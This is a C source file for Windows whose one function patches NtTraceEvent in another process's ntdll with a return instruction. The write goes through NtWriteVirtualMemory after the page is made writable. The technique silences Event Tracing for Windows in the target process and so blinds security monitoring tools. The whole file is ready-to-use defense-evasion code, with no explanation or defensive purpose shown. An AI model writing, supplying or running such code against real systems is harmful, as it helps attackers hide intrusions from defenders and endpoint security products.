#include <windows.h>
#include <stdint.h>

typedef LONG (NTAPI *pfnNtWriteVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    ULONG NumberOfBytesToWrite,
    PULONG NumberOfBytesWritten
);

int patch_remote_ntdll(DWORD pid) {
    HANDLE hProc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid);
    if (!hProc) {
        return 1;
    }

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        CloseHandle(hProc);
        return 1;
    }

    FARPROC pNtTraceEvent = GetProcAddress(ntdll, "NtTraceEvent");
    pfnNtWriteVirtualMemory fnNtWriteVirtualMemory =
        (pfnNtWriteVirtualMemory)GetProcAddress(ntdll, "NtWriteVirtualMemory");
    if (!pNtTraceEvent || !fnNtWriteVirtualMemory) {
        CloseHandle(hProc);
        return 1;
    }

    LPVOID pageAddr = (LPVOID)((BYTE *)pNtTraceEvent - 0x100);
    DWORD oldProtect = 0;
    if (!VirtualProtectEx(hProc, pageAddr, 0x101, PAGE_READWRITE, &oldProtect)) {
        CloseHandle(hProc);
        return 1;
    }

    BYTE retInsn = 0xC3;
    ULONG written = 0;
    fnNtWriteVirtualMemory(hProc, (PVOID)pNtTraceEvent, &retInsn, 1, &written);
    VirtualProtectEx(hProc, pageAddr, 0x101, oldProtect, &oldProtect);

    CloseHandle(hProc);
    return 0;
}
